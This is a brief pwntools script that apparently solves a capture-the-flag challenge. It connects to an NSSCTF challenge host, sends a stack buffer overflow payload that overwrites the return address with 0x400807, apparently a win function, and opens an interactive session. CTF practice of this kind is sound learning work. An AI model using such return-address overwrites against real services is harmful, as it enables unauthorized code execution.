from pwn import *

p = remote("node5.anna.nssctf.cn", "23586")

flag_add = 0x0000000000400807
payload = b'a' * (0x2 + 8) + p64(flag_add)

p.sendline(payload)
p.interactive()